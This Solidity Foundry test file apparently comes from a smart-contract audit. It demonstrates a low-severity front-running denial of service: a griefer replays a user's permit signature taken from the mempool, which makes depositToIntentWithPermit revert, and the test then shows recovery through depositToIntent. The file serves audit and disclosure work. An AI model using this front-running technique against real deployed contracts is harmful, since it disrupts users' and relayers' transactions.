// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {Test} from "forge-std/Test.sol";
import {TrailsIntentEntrypoint} from "src/TrailsIntentEntrypoint.sol";
import {PermitToken} from "test/nexus/EntrypointFuzz.t.sol";

/// L: depositToIntentWithPermit calls permit() without try/catch -> anyone can front-run the permit and make
/// the relayer's tx revert (recoverable through depositToIntent, hence Low).
contract PermitFrontrunTest is Test {
    TrailsIntentEntrypoint ep;
    PermitToken tok;
    uint256 pk = 0xB0B;
    address user;

    function setUp() public {
        ep = new TrailsIntentEntrypoint();
        tok = new PermitToken();
        user = vm.addr(pk);
        tok.mint(user, 100e18);
    }

    function test_L_permitFrontrunDoS() public {
        uint256 amount = 10e18;
        uint256 fee = 1e18;
        uint256 deadline = block.timestamp + 1 hours;
        bytes32 ph = keccak256(
            abi.encode(
                keccak256("Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)"),
                user,
                address(ep),
                amount + fee,
                tok.nonces(user),
                deadline
            )
        );
        (uint8 pv, bytes32 pr, bytes32 ps) =
            vm.sign(pk, keccak256(abi.encodePacked("\x19\x01", tok.DOMAIN_SEPARATOR(), ph)));
        bytes32 ih = keccak256(
            abi.encode(
                ep.TRAILS_INTENT_TYPEHASH(), user, address(tok), amount, address(0xBEEF), deadline, block.chainid, 0, fee, address(0xFEE)
            )
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, keccak256(abi.encodePacked("\x19\x01", ep.DOMAIN_SEPARATOR(), ih)));

        // griefer copies the permit from the mempool
        vm.prank(address(0xBAD));
        tok.permit(user, address(ep), amount + fee, deadline, pv, pr, ps);

        vm.expectRevert();
        ep.depositToIntentWithPermit(
            user, address(tok), amount, amount + fee, address(0xBEEF), deadline, 0, fee, address(0xFEE), pv, pr, ps, v, r, s
        );
        // recoverable through the non-permit path with the same intent signature
        ep.depositToIntent(user, address(tok), amount, address(0xBEEF), deadline, 0, fee, address(0xFEE), v, r, s);
        assertEq(tok.balanceOf(address(0xBEEF)), amount);
    }
}
